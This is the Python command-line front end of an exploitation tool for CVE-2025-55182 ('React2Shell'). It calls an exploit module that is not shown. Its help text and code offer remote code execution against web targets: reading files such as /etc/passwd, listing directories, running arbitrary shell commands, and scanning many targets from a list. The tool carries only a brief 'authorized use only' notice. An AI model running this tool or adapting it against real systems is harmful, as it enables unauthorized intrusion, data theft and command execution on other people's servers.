#!/usr/bin/env python3
"""
CLI entry point for React2Shell scanner

Provides command-line interface for CVE-2025-55182 detection and exploitation.
"""

import argparse
import json
import os
import sys
from datetime import datetime

from exploit import React2ShellExploit
from utils import Color


def main():
    """Main CLI entry point"""
    parser = argparse.ArgumentParser(
        description='CVE-2025-55182 (React2Shell) Exploitation Tool - AUTHORIZED USE ONLY',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Detection (safe - no code execution)
  %(prog)s https://example.com

  # Test specific endpoint (when root path doesn't exist)
  %(prog)s --endpoint /login https://example.com

  # Read a file
  %(prog)s --method read-file https://example.com /etc/passwd

  # List directory
  %(prog)s --method list-dir https://example.com /app

  # Execute command
  %(prog)s --method exec-cmd https://example.com "whoami"

  # Test multiple targets from file
  %(prog)s --targets targets.txt --output results.json

  # Dry run (show payload without sending)
  %(prog)s --dry-run --verbose https://example.com

Methods:
  auto          - Run safe-probe only (detection mode) [DEFAULT]
  safe-probe    - Parser error detection (no code execution)
  read-file     - Read file contents via RCE (detects errors: ENOENT, EISDIR, EACCES)
  list-dir      - List directory contents via RCE
  exec-cmd      - Execute arbitrary shell command via RCE

Legal Notice:
  This tool is for AUTHORIZED security testing only.
  Unauthorized use is illegal under computer security laws.
        '''
    )

    # Positional arguments
    parser.add_argument('target', nargs='?', help='Target URL (e.g., https://example.com)')
    parser.add_argument('path', nargs='?',
                        help='File path, directory path, or shell command (depending on method)')

    # Optional arguments
    parser.add_argument('--targets', help='File with list of target URLs (one per line)')
    parser.add_argument('--method', default='auto',
                        choices=['safe-probe', 'read-file', 'list-dir', 'exec-cmd', 'auto'],
                        help='Exploitation method (default: auto)')
    parser.add_argument('--endpoint', help='Custom endpoint path to test (e.g., /login, /dashboard)')
    parser.add_argument('--output', help='Output results to JSON file')
    parser.add_argument('--verbose', action='store_true', help='Enable verbose output')
    parser.add_argument('--dry-run', action='store_true', help='Show payload without sending')

    args = parser.parse_args()

    # Validation
    if not args.target and not args.targets:
        parser.error("Either TARGET (positional) or --targets is required")

    # Method-specific validation
    if args.target:
        if args.method == 'read-file' and not args.path:
            parser.error("read-file method requires PATH argument (file path)")
        if args.method == 'list-dir' and not args.path:
            parser.error("list-dir method requires PATH argument (directory path)")
        if args.method == 'exec-cmd' and not args.path:
            parser.error("exec-cmd method requires PATH argument (shell command)")

    # Single target mode
    if args.target:
        run_single_target(args)
    # Multiple targets mode
    elif args.targets:
        run_multiple_targets(args)


def run_single_target(args):
    """Run exploit against a single target"""
    # Determine file_path and command based on method
    file_path = args.path if args.path else '/flag.txt'
    command = args.path if args.method == 'exec-cmd' else None

    exploit = React2ShellExploit(
        target=args.target,
        method=args.method,
        verbose=args.verbose,
        dry_run=args.dry_run,
        file_path=file_path,
        command=command,
        endpoint=args.endpoint
    )

    result = exploit.run()

    # Print result - handle different return formats
    is_vuln = result.get('vulnerable', False) or result.get('success', False)

    if is_vuln:
        print(f"\n{Color.RED}{Color.BOLD}[!!!] TARGET IS VULNERABLE TO CVE-2025-55182{Color.END}")
        print(f"{Color.RED}Method: {result['method']}{Color.END}")

        # Display results based on method
        if 'file_content' in result and result['file_content']:
            print(f"{Color.GREEN}{Color.BOLD}[FILE CONTENT]:{Color.END}")
            print(result['file_content'])
        elif 'listing' in result:
            # Already printed by list_directory method
            pass
        elif 'output' in result:
            # Already printed by exec_command method
            pass

        print(f"{Color.CYAN}Details: {result['details']}{Color.END}")
    else:
        # Check if it's an error
        if 'error' in result:
            print(f"\n{Color.YELLOW}[!] Operation failed{Color.END}")
            print(f"Error: {result.get('error')}")
            print(f"Details: {result['details']}")
        else:
            print(f"\n{Color.GREEN}[✓] Target appears NOT VULNERABLE (or method N/A){Color.END}")
            print(f"Method tested: {result['method']}")
            print(f"Details: {result['details']}")

    # Save to file if requested
    if args.output:
        output_data = {
            'target': args.target,
            'timestamp': datetime.now().isoformat(),
            'result': result
        }
        with open(args.output, 'w') as f:
            json.dump(output_data, f, indent=2)
        print(f"\n[*] Results saved to: {args.output}")


def run_multiple_targets(args):
    """Run exploit against multiple targets from a file"""
    if not os.path.exists(args.targets):
        print(f"{Color.RED}[✗] Targets file not found: {args.targets}{Color.END}")
        return

    with open(args.targets, 'r') as f:
        targets = [line.strip() for line in f if line.strip() and not line.startswith('#')]

    print(f"[*] Testing {len(targets)} targets...")

    # Determine file_path and command based on method
    file_path = args.path if args.path else '/flag.txt'
    command = args.path if args.method == 'exec-cmd' else None

    results = []
    for i, target in enumerate(targets, 1):
        print(f"\n{Color.CYAN}[{i}/{len(targets)}] Testing: {target}{Color.END}")

        exploit = React2ShellExploit(
            target=target,
            method=args.method,
            verbose=args.verbose,
            dry_run=args.dry_run,
            file_path=file_path,
            command=command,
            endpoint=args.endpoint
        )

        result = exploit.run()
        results.append({
            'target': target,
            'result': result
        })

        is_vuln = result.get('vulnerable', False) or result.get('success', False)
        if is_vuln:
            print(f"{Color.RED}[!!!] VULNERABLE{Color.END}")
        else:
            print(f"{Color.GREEN}[✓] Not vulnerable{Color.END}")

    # Summary
    vulnerable_count = sum(1 for r in results
                         if r['result'].get('vulnerable', False) or r['result'].get('success', False))
    print(f"\n{Color.BOLD}=== SUMMARY ==={Color.END}")
    print(f"Total targets: {len(results)}")
    print(f"{Color.RED}Vulnerable: {vulnerable_count}{Color.END}")
    print(f"{Color.GREEN}Not vulnerable: {len(results) - vulnerable_count}{Color.END}")

    # Save results
    if args.output:
        output_data = {
            'scan_timestamp': datetime.now().isoformat(),
            'total_targets': len(results),
            'vulnerable_count': vulnerable_count,
            'results': results
        }
        with open(args.output, 'w') as f:
            json.dump(output_data, f, indent=2)
        print(f"\n[*] Results saved to: {args.output}")


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Color.YELLOW}[!] Interrupted by user{Color.END}")
        sys.exit(1)
    except Exception as e:
        print(f"{Color.RED}[✗] Error: {e}{Color.END}")
        if '--verbose' in sys.argv:
            import traceback
            traceback.print_exc()
        sys.exit(1)
